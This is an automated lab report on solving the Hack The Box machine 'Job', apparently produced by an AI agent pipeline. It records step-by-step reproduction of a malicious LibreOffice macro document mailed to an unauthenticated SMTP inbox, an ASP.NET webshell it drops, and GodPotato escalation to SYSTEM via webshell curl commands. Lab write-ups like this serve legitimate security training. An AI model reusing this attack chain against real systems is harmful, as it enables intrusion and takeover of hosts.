# Job (HTB machine 757)

- **Difficulty** 37 (Medium), Windows
- **Started** 2026-12-26T22:45:16Z, IP `10.129.234.73`
- **ArTeX task** 159
- **User flag** `7a43b368370885c6ac9a38f1b6c501f1` — accepted
- **Root flag** `5e8c7000b61336a5fb1ac4f5c8db475a` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261226T213525Z-3a6ce8cb` — 102 blobs referencing `10.129.234.73`.
- ArTeX task `159`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Unauthenticated SMTP-to-LibreOffice macro auto-execution gives code execution as jack.black (finding #312, `client-side-code-execution`)
  - **high** — SeImpersonatePrivilege on IIS DefaultAppPool escalated to SYSTEM via GodPotato (finding #313, `privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.234.73 (JOB, Windows; HTB "Job"), services: 25/tcp hMailServer smtpd, 80/tcp Microsoft-IIS/10.0, 445/tcp Microsoft-ds, 3389/tcp RDP, 5985/tcp WinRM. (finding #312)
- Interface: unauthenticated SMTP submission to career@job.local (any MAIL FROM, no AUTH) combined with the automated LibreOffice document reader bound to that mailbox. (finding #312)
- Payload: application/vnd.oasis.opendocument.text attachment (resume.odt) containing Basic/Standard/Shell.xml (Sub AutoOpen → Shell(...)) and a script:event-listener for dom:load in content.xml pointing at vnd.sun.star.script:Standard.Shell.AutoOpen?language=Basic&location=document. (finding #312)
- Post-exploitation artifacts created: C:\inetpub\wwwroot\shell.aspx, C:\inetpub\wwwroot\run.txt, C:\inetpub\wwwroot\u.txt, C:\inetpub\wwwroot\u_<path>.txt (copies of user.txt), C:\inetpub\wwwroot\winini.txt. (finding #312)
- Asset: HTB "Job" — 10.129.234.73 (Windows Server, IIS/ASP.NET). (finding #313)
- Interface: POST http://10.129.234.73/shell.aspx (parameter c, ASP.NET webshell dropped in C:\inetpub\wwwroot). (finding #313)
- Identity: iis apppool\defaultapppool (the DefaultAppPool worker process). (finding #313)
- Misconfigured privilege: SeImpersonatePrivilege (and SeCreateGlobalPrivilege) enabled for the app-pool identity. (finding #313)
- Prerequisite (separate finding, id 313 / node 2014 sibling finding 312): job\jack.black is in JOB\developers, which has Full Control on C:\inetpub\wwwroot; the malicious ODT macro dropped shell.aspx there. This report covers only the privilege-escalation step. (finding #313)
- Payload: GodPotato-NET4.exe (v1.20, HTTPS release download was saved locally as GodPotato-NET4.exe; placed at C:\ProgramData\gp.exe). (finding #313)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #312 (high, `client-side-code-execution`) — Unauthenticated SMTP-to-LibreOffice macro auto-execution gives code execution as jack.black**
- **Enumeration / affected scope:** (1) Host: 10.129.234.73 (JOB, Windows; HTB "Job"), services: 25/tcp hMailServer smtpd, 80/tcp Microsoft-IIS/10.0, 445/tcp Microsoft-ds, 3389/tcp RDP, 5985/tcp WinRM. (2) Interface: unauthenticated SMTP submission to career@job.local (any MAIL FROM, no AUTH) combined with the automated LibreOffice document reader bound to that mailbox. (3) Payload: application/vnd.oasis.opendocument.text attachment (resume.odt) containing Basic/Standard/Shell.xml (Sub AutoOpen → Shell(...)) and a script:event-listener for dom:load in content.xml pointing at vnd.sun.star.script:Standard.Shell.AutoOpen?language=Basic&location=document. (4) Post-exploitation artifacts created: C:\inetpub\wwwroot\shell.aspx, C:\inetpub\wwwroot\run.txt, C:\inetpub\wwwroot\u.txt, C:\inetpub\wwwroot\u_<path>.txt (copies of user.txt), C:\inetpub\wwwroot\winini.txt.
- **Attack path:** The target's public website (http://10.129.234.73/, IIS 10.0) invites applicants to e-mail a CV as a LibreOffice document to career@job.local. The hMailServer SMTP service on port 25 accepts unauthenticated mail for that recipient, and the mailbox is opened by an automated reader in LibreOffice as job\jack.black. A malicious ODT whose embedded StarBasic AutoOpen routine is bound to the document dom:load event therefore executes an arbitrary PowerShell command with no user interaction, giving remote code execution as job\jack.black and allowing C:\inetpub\wwwroot to be written.
- **Key reproduction steps:** (1) Confirm the target services and the recruitment hint: (2) Verify unauthenticated SMTP acceptance of the mailbox: (3) Build the malicious ODT: take any LibreOffice ODT template that has (or add) Basic/Standard/Shell.xml, replace the module with Sub AutoOpen calling Shell("cmd.exe /C ""powershell.exe -nop -w hidden -ep bypass -enc <BASE64_UTF16LE_PS>"""), and ensure content.xml contains <script:event-listener script:language="ooo:script" script:event-name="dom:load" xlink:href="vnd.sun.star.script:Standard.Shell.AutoOpen?language=Basic&amp;location=document" xlink:type="simple"/>. Repack the ZIP keeping mimetype first and STORED (see PoC script). (4) The PowerShell payload writes C:\inetpub\wwwroot\shell.aspx (ASP.NET C# cmd.exe /c <c> webshell, form/query parameter c), writes whoami + timestamp to C:\inetpub\wwwroot\run.txt, and copies any C:\Users\**\user.txt to C:\inetpub\wwwroot\u.txt. (5) Send the message unauthenticated via smtplib to 10.129.234.73:25 as MAIL FROM:<recruiter@example.com>, RCPT TO:<career@job.local>, Subject "Application - resume attached", attachment resume.odt (17,544-byte MIME). (6) Poll http://10.129.234.73/u.txt and run.txt; after ~35 s they return 200 with the user flag / job\jack.black identity. Confirm command execution: curl --noproxy '*' -X POST --data-urlencode 'c=whoami & hostname' http://10.129.234.73/shell.aspx → iis apppool\defaultapppool / job.
- **Outcome / measured impact:** 1 of 1 malicious e-mails sent triggered execution (sent 22:49:19 UTC; u.txt first returned HTTP 200 at 22:49:54 UTC, i.e. ~35 s after acceptance; the polling sequence saw 404 at 22:49:27, :33, :38, :43, :49 and 200 at :54). 1 of 37 candidate recipient names accepted during RCPT enumeration (career → 250 OK; all other 36 names → 550 Unknown user, e.g. nobody@job.local → 550 Unknown user). VRFY is disabled (502 per finding metadata), so the mailbox had to be found by RCPT probing and the website hint. Code execution proven twice: (a) PowerShell payload created three files in C:\inetpub\wwwroot — shell.aspx, run.txt (job\jack.black | 2026-12-26T22:49:10.9295643+00:00), and u.txt (user.txt contents); (b) the dropped webshell itself executed whoami & hostname as iis apppool\defaultapppool / job. Proof basis: executed live against 10.129.234.73; artifacts were then used to read root.txt as SYSTEM (finding 313, <hex omitted>). Not measurable from this evidence: the exact LibreOffice version and the reader process name/identity (only the resulting job\jack.black process identity in run.txt, JOB\developers write rights to wwwroot, and the ~35 s response latency are observed).

**Finding #313 (high, `privilege-escalation`) — SeImpersonatePrivilege on IIS DefaultAppPool escalated to SYSTEM via GodPotato**
- **Enumeration / affected scope:** (1) Asset: HTB "Job" — 10.129.234.73 (Windows Server, IIS/ASP.NET). (2) Interface: POST http://10.129.234.73/shell.aspx (parameter c, ASP.NET webshell dropped in C:\inetpub\wwwroot). (3) Identity: iis apppool\defaultapppool (the DefaultAppPool worker process). (4) Misconfigured privilege: SeImpersonatePrivilege (and SeCreateGlobalPrivilege) enabled for the app-pool identity. (5) Prerequisite (separate finding, id 313 / node 2014 sibling finding 312): job\jack.black is in JOB\developers, which has Full Control on C:\inetpub\wwwroot; the malicious ODT macro dropped shell.aspx there. This report covers only the privilege-escalation step. (6) Payload: GodPotato-NET4.exe (v1.20, HTTPS release download was saved locally as GodPotato-NET4.exe; placed at C:\ProgramData\gp.exe).
- **Attack path:** The IIS application pool identity (iis apppool\defaultapppool) that executes C:\inetpub\wwwroot\shell.aspx on the HTB "Job" host (10.129.234.73) holds SeImpersonatePrivilege (Enabled). Using GodPotato-NET4, the webshell coerces the RPCSS/DCOM token of a NT AUTHORITY\SYSTEM process (PID 888) and spawns cmd.exe as NT AUTHORITY\SYSTEM, granting full Administrator-level command execution and read access to C:\Users\Administrator\Desktop\root.txt.
- **Key reproduction steps:** (1) Confirm the execution identity: curl -sS --noproxy '*' -X POST --data-urlencode 'c=whoami & hostname' http://10.129.234.73/shell.aspx Expected: iis apppool\defaultapppool and job. (2) Enumerate token privileges: curl -sS --noproxy '*' -X POST --data-urlencode 'c=whoami /priv' http://10.129.234.73/shell.aspx Confirm SeImpersonatePrivilege ... Enabled. (3) Upload GodPotato to a writable location (C:\ProgramData): c=echo <chunk>>>C:\ProgramData\gp.b64 (first chunk >), 26 chunks for a 76,460-byte base64 string. c=powershell -c "[IO.File]::WriteAllBytes('C:\ProgramData\gp.exe',[Convert]::FromBase64String((Get-Content -Raw 'C:\ProgramData\gp.b64')))" c=certutil -hashfile C:\ProgramData\gp.exe MD5 Expected: <hex omitted>. (4) Run GodPotato to spawn a SYSTEM shell: curl -sS --noproxy '*' -X POST --data-urlencode 'c=C:\ProgramData\gp.exe -cmd "cmd /c whoami"' http://10.129.234.73/shell.aspx Expected log lines: CurrentUser: NT AUTHORITY\SYSTEM, process start with pid <N>, nt authority\system. (5) Read the Administrator flag as SYSTEM: curl -sS --noproxy '*' -X POST --data-urlencode 'c=C:\ProgramData\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"' http://10.129.234.73/shell.aspx Expected: <hex omitted>.
- **Outcome / measured impact:** Privilege boundary crossed: iis apppool\defaultapppool → NT AUTHORITY\SYSTEM (1 escalation path executed live, 1/1 attempts successful). Command output returned as SYSTEM: whoami → nt authority\system; type C:\Users\Administrator\Desktop\root.txt → <hex omitted> (flag file read 1/1). Target token hijack evidence from GodPotato log: PID : 888 Token:<redacted> User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation, Find System Token : True, CurrentUser: NT AUTHORITY\SYSTEM, process start with pid 5440. Tool integrity: uploaded GodPotato-NET4.exe = 57,344 bytes, MD5 <hex omitted>, MD5 re-verified on target with certutil. What was not blocked: the app pool token allowed impersonation without restriction; no UAC/PPL/AppLocker or privilege-removal defense intervened. Proof basis: executed live against 10.129.234.73 via the webshell (commands run over HTTP POST to shell.aspx).

### Privilege escalation

- **Finding #312 (high) — Unauthenticated SMTP-to-LibreOffice macro auto-execution gives code execution as jack.black:** The target's public website (http://10.129.234.73/, IIS 10.0) invites applicants to e-mail a CV as a LibreOffice document to career@job.local. The hMailServer SMTP service on port 25 accepts unauthenticated mail for that recipient, and the mailbox is opened by an automated reader in LibreOffice as job\jack.black. A malicious ODT whose embedded StarBasic AutoOpen routine is bound to the document dom:load event therefore executes an arbitrary PowerShell command with no user interaction, giving remote code execution as job\jack.black and allowing C:\inetpub\wwwroot to be written.
- **Finding #313 (high) — SeImpersonatePrivilege on IIS DefaultAppPool escalated to SYSTEM via GodPotato:** The IIS application pool identity (iis apppool\defaultapppool) that executes C:\inetpub\wwwroot\shell.aspx on the HTB "Job" host (10.129.234.73) holds SeImpersonatePrivilege (Enabled). Using GodPotato-NET4, the webshell coerces the RPCSS/DCOM token of a NT AUTHORITY\SYSTEM process (PID 888) and spawns cmd.exe as NT AUTHORITY\SYSTEM, granting full Administrator-level command execution and read access to C:\Users\Administrator\Desktop\root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 757).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=159` has status `done`, completed `2026-12-26T22:52:57.540928+00:00`.
- Findings recorded for this task: 2 (finding IDs #312, #313).

### Source references

- Queue entry: `notes/queue.json` (id 757, slug `job-757`, state `solved`, retired `true`).
- Task record: `data/tasks/159/` (38 files; task name `HTB Job (10.129.234.73)`).
- Local ARTEX task DB findings: #312, #313.
- Captured transcripts: `data/transcripts/conv-313.jsonl`, `data/transcripts/conv-314.jsonl`, `data/transcripts/exp159-planner.jsonl`, `data/transcripts/exp159-worker-i2009.jsonl`, `data/transcripts/exp159-worker-i2016.jsonl`, `data/transcripts/exp159-worker-i2020.jsonl`, `data/transcripts/exp159-worker-i2021.jsonl`, `data/transcripts/exp159-worker-i2024.jsonl`.
- Collector LLM blobs: run `20261226T213525Z-3a6ce8cb` — 102 blobs referencing `10.129.234.73`.
